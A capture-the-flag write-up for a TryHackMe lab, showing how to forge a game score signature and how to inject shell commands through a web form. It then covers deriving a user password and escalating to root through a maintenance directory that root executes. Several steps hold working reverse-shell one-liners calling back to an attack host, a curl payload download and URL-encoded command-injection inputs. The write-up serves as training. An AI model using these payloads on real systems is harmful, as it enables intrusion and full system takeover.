---
Title: "SQ1: The Unwinnable Game"
Description: The Unwinnable game and the start to Sidequests 2026!
Link: https://tryhackme.com/room/sq1-the-unwinnable-game-se4d
Topics:
  - reverse-shell
  - privilege-escalation
Tools:
  - nmap
  - Burp Suite
  - curl
  - Browser Developer tools
  - Java Script
THM Difficulty: Easy
THM Estimation: 60 minutes
---
#challenge
# Challenge
## Welcome to Cypher Creek
You came up here for a quiet month off. Five of you, from Wareville. The kind of people who get paid to break into things, and who still, somehow, fell for this year's phish. A cabin, some snow, no laptops. That was the plan.

Then you met Sheriff Hashley at the diner, and she poured you the last of the coffee, and she told you about the Creek.

“Five years now. Whole town got locked up one winter (tills, records, the lot) and a note went up on the portal in the square. Said if we ever wanted our files back, all we had to do was beat the game. Just beat the game. Folks have been feeding that thing quarters and nerve ever since. Nobody's ever won. I don't think anybody's meant to.”

She nodded at the window, up toward the peak none of you could quite see through the weather.

“They say it's the Yeti. They always say it's the Yeti. Maybe this year somebody who knows what they're lookin' at could prove it.”

You put your coffee down. Nobody said anything. You all just knew.

The ransom portal is still up in the square, taunting the town. That's where this starts, not by beating the Yeti's game, but by refusing to play it fair.

## Your Objective
- Take back the town's files, work your way onto the machine behind the portal, and find out who's really running it.
- There are 5 flags on this box. Submit each one below as you find it.

## Rules of Engagement
▸ Scope: the single target box for this room, over your VPN connection.
▸ Flag format: THM{...}
▸ Everything you need is on the box or in your browser. No flag needs a wordlist, an external service, or a brute-force attack on the platform. If you're spraying passwords, you've wandered off.

Start the machine, give it a minute to boot, and go lose a few rounds first.

# Questions
- [[#Challenge 1 - Claim the prize the game always promised]]
- [[#Challenge 2 - Your first foothold on the machine]]
- [[#Challenge 3 - The relay left notes to itself]]
- [[#Challenge 4 - The same recipe, every time]]
- [[#Challenge 5 - Who really runs the relay]]

# Decoding the task
- **Beat the game**: So there is a game somewhere and we must beat it.
- **The ransom portal**: there must be some sort of web application hosting a portal.
- **Take back the town's files**: we probably need to access some files on the web server.
- **work your way onto the machine behind the portal**: multiple layers to reach to the goal.
- There are **5 flags**

>[!Important] Important
>This note is important: No flag needs a wordlist, an external service, or a brute-force attack on the platform. If you're spraying passwords, you've wandered off.

>[!Note] Attackbox
>This write-up assumes the TryHackMe provided attackbox is used, and therefore, the tools and wordlists from the machine is used. Should you use your own attackbox, then you will need to source the tools and wordlists yourself.

# Initial recon

```bash
TARGET=10.112.146.225
```

```bash
nmap -sS $TARGET -p-
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-20 22:38 UTC
Nmap scan report for ip-10-112-146-225.eu-central-1.compute.internal (10.112.146.225)
Host is up (0.00052s latency).
Not shown: 65533 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
31337/tcp open  Elite

Nmap done: 1 IP address (1 host up) scanned in 3.42 seconds
```

The portal is behind the port `31337`:

```bash
curl -I http://$TARGET:31337
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.12.3
Date: Sun, 20 Dec 2026 22:42:57 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1654
Connection: close
```

Winning the game is impossible. It doesn't allow one to win after the second click The challenge also says it:

```
The ransom portal is still up in the square, taunting the town. That's where this starts, not by beating the Yeti's game, but by refusing to play it fair.
```

![[SQ1_1.png]]

# Challenge 1 - Claim the prize the game always promised
After few times playing the game, it's obvious that it is not possible to beat the game by playing it fair. AfterLooking at the main page's source code, the source code is quite basic, and has two `js` files:

```html
<script src="/static/sha256.js"></script>
<script src="/static/game.js"></script>
```

Before we start reading the `.js` files, let's see what the portal is doing when we play the game and lose. Using Burp suite, capture the traffic:
## Brup capture

```http
POST /api/score HTTP/1.1
Host: 10.112.146.225:31337
Content-Length: 84
Accept-Language: en-US,en;q=0.9
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://10.112.146.225:31337
Referer: http://10.112.146.225:31337/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

{"score":1,"sig":"6c80b5b94729b9c623a81d75daa98d98460f155f2e1d7d68441784c0f9fbb7d4"}
```

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.12.3
Date: Sun, 20 Dec 2026 22:47:00 GMT
Content-Type: application/json
Content-Length: 24
Connection: close

{"ok":true,"won":false}

```

When the game is over, the portal sends a POST request to `/api/score` and includes `json` data: the score (in this case only 1 yeti was clicked), and a sig (most likely some sort of signature). Attempting to modify the score using Burp fails, because the signature does not match: it needs to be calculated based on the score.

from `games.js`: few facts are revealed:
1. the `SCORE_SECRET` value
2. the logic in the `submitScore`. 

Both are important to beat the game. We're on the right track because the game description says it too: `That's where this starts, not by beating the Yeti's game, but by refusing to play it fair.`

```js
const SCORE_SECRET = "yeti-loves-round-numbers";

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  const resultEl = document.getElementById("result-message");
  if (data.won) {
    resultEl.textContent = data.message + " Redirecting to the vault...";
    setTimeout(() => {
      window.location.href = "/vault";
    }, 1200);
  } else if (data.ok) {
    resultEl.textContent = "Not this time. Nobody beats the Yeti's game.";
  } else {
    resultEl.textContent = "Error: " + data.error;
  }
}
```

## Fabricating the score
One way is to use the browser's developer tools to run the `.js` function:

1. Open the developer tools
2. Go to the "Console" tab
3. Type these two commands:

```js
allow pasting
const SCORE_SECRET = "yeti-loves-round-numbers";
```

4. Then open the `sha256.js` file in the browser.
5. Copy the complete contents.
6. Paste it into the "Console" tab.
7. Type in these two commands into the "Console" too. The `100`, is our score.

```js
const result = hmacSha256Hex(SCORE_SECRET, String(100));
console.log(result);
```

![[SQ1_2.png]]

>[!Note] Why 100?
>The max score we were able to reach by playing fair was only 2. After few trial/error, I chose 100 and it worked. Later on, when we have access to the code, we will see that we need a score higher than 50. You can choose any number above 50. 

The output of the `hmacSha256Hex` function is a signature. We now have a proper signature to pass to the `POST /api/score`:

```txt
ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9
```

## Beating the game
Now that we have a properly generated signature, let's beat the game:

1. In Burp proxy, turn on the "Intercept" to capture the traffic.
2. In the Burp browser, play a game till it ends and you lose.
3. In the Burp proxy, modify the waiting request's json parameters: (the `score` and the `sig` values)

from:

```http
POST /api/score HTTP/1.1
Host: 10.112.146.225:31337
Content-Length: 84
Accept-Language: en-US,en;q=0.9
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://10.112.146.225:31337
Referer: http://10.112.146.225:31337/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

{"score":2,"sig":"b2b03d376a86a1bcd8bdc46a910878b14d8b885ff36e8d45092ab70a067d0575"}
```

to 

```http
POST /api/score HTTP/1.1
Host: 10.112.146.225:31337
Content-Length: 84
Accept-Language: en-US,en;q=0.9
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://10.112.146.225:31337
Referer: http://10.112.146.225:31337/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

{"score":100,"sig":"ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9"}
```

4. Now forward the request. The response will now be:

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.12.3
Date: Sun, 20 Dec 2026 23:03:55 GMT
Content-Type: application/json
Content-Length: 69
Vary: Cookie
Set-Cookie: session=eyJ3b24iOnRydWV9.ayhe2w.SClsYDgjT6tAGGAeXa8oD7G9CIk; HttpOnly; Path=/
Connection: close

{"message":"That's... not supposed to happen.","ok":true,"won":true}
```

```http
GET /vault HTTP/1.1
Host: 10.112.146.225:31337
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.112.146.225:31337/
Accept-Encoding: gzip, deflate, br
Cookie: session=eyJ3b24iOnRydWV9.ayhe2w.SClsYDgjT6tAGGAeXa8oD7G9CIk
Connection: keep-alive

```

![[SQ1_3.png]]

BINGO! the flag is: `THM{never_xxxx}`

# Challenge 2 - Your first foothold on the machine
Now that we have beat the game, we're redirected to `/vault`. There is a text box where we can type in something and click on the "Recover" button. This sends a `POST /api/recover` request with the `household=test` set to the value we typed in (in the case `test`):

```http
POST /api/recover HTTP/1.1
Host: 10.112.146.225:31337
Content-Length: 14
Accept-Language: en-US,en;q=0.9
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Accept: */*
Origin: http://10.112.146.225:31337
Referer: http://10.112.146.225:31337/vault
Accept-Encoding: gzip, deflate, br
Cookie: session=eyJ3b24iOnRydWV9.ayhe2w.SClsYDgjT6tAGGAeXa8oD7G9CIk
Connection: keep-alive

household=test
```

The response includes data in `json` format:

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.12.3
Date: Sun, 20 Dec 2026 23:07:08 GMT
Content-Type: application/json
Content-Length: 165
Vary: Cookie
Connection: close

{"output":"[recover] searching the Cypher Stream for 'test'...\n[recover] no bundle for 'test' in the stream.\n[recover] check the household name and try again.\n"}

```

>[!Note] Trial and error
>After some trial and error, I discovered that I can pass a second command to the text box using `|`. For example, to run `pwd`, the text would be: `a | pwd`, which translates to `household=a%20%7C%20pwd` in the HTTP request. 

Here are some examples of what was executed to find the flag:

| Request                                                | Response                                               |
| ------------------------------------------------------ | ------------------------------------------------------ |
| `household=a%20%7C%20pwd`                              | `{"output":"/home/relay/relay-app\n"}`                 |
| `household=a%20%7C%20ls%20%2Fhome%2Frelay`             | `{"output":"relay-app\nuser.txt\nvenv\n"}`             |
| `household=a%20%7C%20cat%20%2Fhome%2Frelay%2Fuser.txt` | `household=a%20%7C%20cat%20%2Fhome%2Frelay%2Fuser.txt` |

BINGO! The flag is in the `/home/relay/user.txt` file: `THM{the_stream_xxxx}`

>[!Note] Reverse shell
>At this stage, a reverse shell could have already been opened to the server. It was more fun to use the text box to navigate the filesystem. At a later stage, a reverse shell will be needed.

# Challenge 3 - The relay left notes to itself
After browsing the file system, I inspected the `/home/relay/relay-app/app.py` file:

```python
household=a%20%7C%20cat%20%20%2Fhome%2Frelay%2Frelay-app%2Fapp.py

@app.route("/api/recover", methods=["POST"])
def api_recover():
    if not session.get("won"):
        return jsonify({"error": "not authorized"}), 403
    household = request.form.get("household", "")
    # Pull the household's bundle back out of the stream and restore it.
    # Deliberately vulnerable: the household name is concatenated straight
    # into the shell command that drives the recovery helper.
    cmd = "/opt/cypher-stream/recover.sh " + household
    try:
        out = subprocess.check_output(
            cmd, shell=True, stderr=subprocess.STDOUT, timeout=10
        ).decode(errors="replace")
    except Exception as exc:  # noqa: BLE001 - intentionally broad for a debug tool
        out = str(exc)
    return jsonify({"output": out})
```

The code, revealed the location of the command `cmd = "/opt/cypher-stream/recover.sh " + household`. Reviewing the `/opt/cypher-stream/recover.sh` file, revealed another location: `queue="/opt/cypher-stream/queue"`:

```txt
household=a%20%7C%20cat%20%20%2Fopt%2Fcypher-stream%2Frecover.sh

name="$1"
queue="/opt/cypher-stream/queue"
enc="${queue}/${name}.enc"
```

Browsing the `/opt/cypher-stream/` directory, I discovered a file called `flag_enum.txt`, which contains the flag:

```txt
household=a%20%7C%20ls%20%20%2Fopt%2Fcypher-stream%2F

{"output":"flag_enum.txt\nkeygen.py\nqueue\nrecover.sh\nrelay-maintenance-runner.py\n"}
```

Checking the contents of the flag using the `a | cat /opt/cypher-stream/flag_enum.txt`, prints the flag:

```txt
household=a%20%7C%20cat%20%20%2Fopt%2Fcypher-stream%2Fflag_enum.txt

{"output":"THM{the_key_xxxx}\n"}
```

BINGO! The flag is: `THM{the_key_xxxx}`

# Challenge 4 - The same recipe, every time

Continuing to browse the filesystem the `relay` user has access to, I came across the `/opt/cypher-stream/relay-maintenance-runner.py` File. The file is impressive! It executes using `subprocess.run(["/bin/bash", path], timeout=10)` whatever we place in the `/home/operator/maintenance` directory. Best of all? It is executed as `root`. The problem? the `relay` user has no write permissions to the `/home/operator/maintenance` directory. we need to solve that first!

```python
household=a%20%7C%20cat%20%20%2Fopt%2Fcypher-stream%2Frelay-maintenance-runner.py


#!/usr/bin/env python3
"""
Relay maintenance runner.

The operator account is not trusted with sudo. Anything operator needs
done that requires root gets dropped in their maintenance directory
instead and actioned on the next pass.
"""
import os
import pwd
import stat
import subprocess
import time

TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid


def process_once():
    if not os.path.isdir(TASKS_DIR):
        return
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        try:
            st = os.lstat(path)
        except FileNotFoundError:
            continue
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        time.sleep(2)
        try:
            subprocess.run(["/bin/bash", path], timeout=10)
        except Exception:
            pass
        try:
            os.remove(path)
        except FileNotFoundError:
            pass


if __name__ == "__main__":
    while True:
        process_once()
        time.sleep(3)
```

Browsing around more, we come across the `/opt/cypher-stream/keygen.py` file. It generates password for the `operator` user. That's good! we have a way to escalate to `operator`, but how?

```python
household=a%20%7C%20cat%20%20%2Fopt%2Fcypher-stream%2Fkeygen.py

#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"


def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]


if __name__ == "__main__":
    print(operator_password())
```

When the `keygen.py` is executed, we get a password.

```txt
household=a%20%7C%20python3%20%20%2Fopt%2Fcypher-stream%2Fkeygen.py

{"output":"88986b5ea2e6d9c5\n"}
```

## Escalating permissions to operator
The concept is:
- create a reverse shell file that we will copy to the `/home/operator/maintenance` directory. 
- Then upload that file to the server using `relay` user using the web access.
- Use the web access to open a reverse shell.
- Once logged in to the shell as `relay`, use the password we have generated to escalate to `operator`
- then copy the file to the `/home/operator/maintenance` and have it get executed by the `/opt/cypher-stream/relay-maintenance-runner.py` script, which will then open a second reverse shell as `root`.

A lot of steps, let's get started.

1. Create a file called `letmein.sh` on the attack box, with the following content. Make sure the IP address is the IP address of the attack box:

```bash
cat letmein.sh 
bash -i >& /dev/tcp/10.112.104.102:4444 0>&1

```

2. Start a python HTTP server on the default 8000 port. This will allow us to download the file from the attack box. make sure the web server is started from the same directory as the `letmein.sh` file:

```bash
python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

3. In another terminal on the attack box, start the reverse shell listener:
```bash
nc -lvnp 4444
Listening on 0.0.0.0 4444
```

4. On the portal, download the `letmein.sh` file from the attack box: (`a | curl -O http://10.112.104.102:8000/letmein.sh`):

```bash
household=a%20%7C%20curl%20-O%20http%3A%2F%2F10.112.104.102%3A8000%2Fletmein.sh

{"output":"  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current\n                                 Dload  Upload   Total   Spent    Left  Speed\n\r  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0\r100    45  100    45    0     0  12145      0 --:--:-- --:--:-- --:--:-- 15000\n"}
```

5. Ensure the file is downloaded: (`a | ls`):

```txt
household=a%20%7C%20ls

{"output":"app.py\nletmein.sh\nstatic\ntemplates\n"}
```

6. Set the `letmein.sh` to be executable (`a | chmod +x /home/relay/relay-app/letmein.sh`). This could also be done from the reverse shell once we have opened it:

```txt
household=a%20%7C%20chmod%20%2Bx%20%2Fhome%2Frelay%2Frelay-app%2Fletmein.sh

{"output":""}
```

7. Open a reverse shell (`a | bash -c 'bash -i >& /dev/tcp/10.112.104.102/4444 0>&1`). Once the reverse shell is executed, on the attack box, we will have shell access to the server:

```bash
household=a%20%7C%20bash%20-c%20'bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.112.104.102%2F4444%200%3E%261'

nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.112.146.225 34646
bash: cannot set terminal process group (596): Inappropriate ioctl for device
bash: no job control in this shell
relay@tryhackme-2404:~/relay-app$ 
```

8. Change user to `operator` and use the password we have generated earlier:

```bash
relay@tryhackme-2404:/home$ su - operator
su - operator
Password: 88986b5ea2e6d9c5

whoami
operator
```

9. List the home directory of the `operator`. There is the `operator.txt` file. Read the contents and it will reveal the flag for this challenge. 

```bash
ls -ltra
total 32
-rw-r--r-- 1 operator operator  807 Feb 25  2020 .profile
-rw-r--r-- 1 operator operator 3771 Feb 25  2020 .bashrc
-rw-r--r-- 1 operator operator  220 Feb 25  2020 .bash_logout
drwxr-xr-x 5 root     root     4096 Sep 29 05:48 ..
-rw-r--r-- 1 operator operator    0 Sep 29 05:49 .sudo_as_admin_successful
-rw-r----- 1 operator operator  240 Sep 29 06:54 README
drwx------ 2 operator operator 4096 Oct 26 18:04 maintenance
-rw-r----- 1 operator operator   28 Nov  5 12:07 operator.txt
drwxr-x--- 3 operator operator 4096 Nov  5 12:07 .

cat operator.txt
```

BINGO! the flag is: `THM{same_xxxx}`

# Challenge 5 - Who really runs the relay
We already know the steps here:
- start a new reverse shell listener on the attack box.
- copy the `letmein.sh` file to the `/home/operator/maintenance` directory and have it automatically executed.
- escalate to `root`

let's first stabilise the shell:
## Stabilise the shell
Once on the web server's shell, stabilise the shell by using these on the terminal that we have reverse shell access to the web server:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
ctrl+z
stty raw -echo
fg
export TERM=xterm
```

Then read the contents of the `README` file, which tells us the secret which we already have figured out!

```bash
cat README 
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)

```

Here is the content of the `letmein.sh` file. Notice, we need a new port (`4445):

```bash
cat letmein.sh 
/usr/bin/bash -c 'bash -i >& /dev/tcp/10.112.104.102/4445 0>&1'
```

In a new terminal, start a new listener. This time, port 4445:

```bash
nc -lvnp 4445
Listening on 0.0.0.0 4445
```

Copy the file to the maintenance directory:

```bash
cp /home/relay/relay-app/letmein.sh /home/operator/maintenance/
```

And on the terminal, we now have a new connection:

```bash
Connection received on 10.112.146.225 38610
bash: cannot set terminal process group (604): Inappropriate ioctl for device
bash: no job control in this shell
cd /root
root@tryhackme-2404:~# ls -ltra
ls -ltra
total 44
-rw-r--r--  1 root root  161 Dec  5  2019 .profile
-rw-r--r--  1 root root 3106 Dec  5  2019 .bashrc
drwx------  2 root root 4096 Oct 22  2024 .ssh
drwxr-xr-x  4 root root 4096 Oct 22  2024 snap
drwxr-xr-x  3 root root 4096 Oct 22  2024 .local
-rw-------  1 root root    5 Feb 17  2026 .bash_history
-rw-------  1 root root  219 Sep 29 06:54 callback.conf
drwx------  2 root root 4096 Oct 26 17:57 .cache
-rw-------  1 root root   31 Nov  5 12:07 root.txt
drwx------  6 root root 4096 Nov  5 12:09 .
drwxr-xr-x 22 root root 4096 Dec 20 22:28 ..
```

There is a `root.txt` file which contains the flag. Read the contents:

```bash
root@tryhackme-2404:~# cat root.txt
cat root.txt
THM{the_yeti_xxxx}
```

BINGO! the flag is: `THM{the_yeti_xxxx}`